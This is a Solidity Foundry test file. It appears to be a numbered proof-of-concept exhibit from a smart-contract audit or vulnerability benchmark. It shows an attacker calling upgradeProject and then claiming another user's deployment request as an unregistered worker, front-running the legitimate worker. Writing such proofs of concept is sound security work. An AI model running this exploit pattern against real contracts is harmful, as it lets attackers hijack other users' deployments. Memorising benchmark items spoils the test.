// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address user = address(0xB0B);
        address worker = address(0xCAFE);
        address attacker = address(0xA77AC);

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        string memory prop = "base64-proposal";
        string memory url = "https://example.com";

        vm.startPrank(user);
        bytes32 r1 = blueprint.createProjectIDAndDeploymentRequest(p1, prop, url);
        bytes32 r2 = blueprint.createProjectIDAndDeploymentRequest(p2, prop, url);
        vm.stopPrank();

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));
        bytes memory claim1 = abi.encodeWithSelector(sel, p1, r1);
        bytes memory claim2 = abi.encodeWithSelector(sel, p2, r2);

        vm.prank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);
        assertTrue(okBefore, "legit worker claim before failed");

        vm.startPrank(attacker);
        blueprint.upgradeProject(p2);
        bool okAttack = _bypass("unregisteredWorkerClaims", address(blueprint), claim2);
        vm.stopPrank();
        assertTrue(okAttack, "attacker claim failed");

        vm.prank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        assertFalse(okAfter, "legit worker claim after should revert");

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(r2);
        assertEq(deployWorkerAddr, attacker, "attacker not assigned");
    }
}
